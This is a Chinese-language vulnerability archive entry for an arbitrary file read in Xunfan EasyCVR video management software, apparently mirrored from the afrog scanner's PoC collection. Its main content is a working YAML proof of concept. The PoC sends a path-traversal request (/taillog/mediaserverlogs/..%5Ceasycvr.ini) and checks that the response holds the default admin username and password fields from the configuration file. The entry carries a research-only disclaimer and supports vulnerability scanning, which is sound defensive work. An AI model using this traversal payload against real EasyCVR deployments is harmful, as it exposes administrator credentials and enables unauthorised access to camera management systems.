---
title: 'xunfan-easycvr-taillog-mediaserverlogs-fileread: 旭帆EasyCVR软件-taillog-mediaserverlogs任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: xunfan easycvr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xunfan-easycvr-taillog-mediaserverlogs-fileread.yaml
biupoc_url: https://poc.biu.life/ti/rasQauLH5WxpNiNQ8pzw6877i4VAVUhrhd9N-IP30NUTH4MlFFYOE4SeyJezZNbTRahCBRv9qNpA7ISzhJlN1c8VPkK9mxZs4PqMSOyBo5juU-7QlxdaI3VVsmKOTsgOpWjZjRJLGtudxyRFSTqM
references:
- https://github.com/adysec/POC/blob/main/wpoc/EasyCVR/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0taillog%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# xunfan-easycvr-taillog-mediaserverlogs-fileread: 旭帆EasyCVR软件-taillog-mediaserverlogs任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rasQauLH5WxpNiNQ8pzw6877i4VAVUhrhd9N-IP30NUTH4MlFFYOE4SeyJezZNbTRahCBRv9qNpA7ISzhJlN1c8VPkK9mxZs4PqMSOyBo5juU-7QlxdaI3VVsmKOTsgOpWjZjRJLGtudxyRFSTqM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：xunfan easycvr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

旭帆EasyCVR软件-taillog-mediaserverlogs任意文件读取

## PoC

```yaml
id: xunfan-easycvr-taillog-mediaserverlogs-fileread

info:
  name: 旭帆EasyCVR软件-taillog-mediaserverlogs任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    旭帆EasyCVR软件-taillog-mediaserverlogs任意文件读取
  tags: xunfan,easycvr,fileread
  created: 2025/01/06

rules:
  r0:
    request:
      method: GET
      path: /taillog/mediaserverlogs/..%5Ceasycvr.ini
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'[user_default]') &&
      response.body.bcontains(b'[base_config]') &&
      response.body.bcontains(b'default_admin_user') &&
      response.body.bcontains(b'default_admin_password') &&
      response.body.bcontains(b'default_admin_role_name')
expression: r0()
```

独立文件：[`pocs/2025/2025_xunfan-easycvr-taillog-mediaserverlogs-fileread-旭帆easycvr软件-taillog-mediaserverlogs任意文件读取.yaml`](../../pocs/2025/2025_xunfan-easycvr-taillog-mediaserverlogs-fileread-旭帆easycvr软件-taillog-mediaserverlogs任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xunfan-easycvr-taillog-mediaserverlogs-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/EasyCVR/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0taillog%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
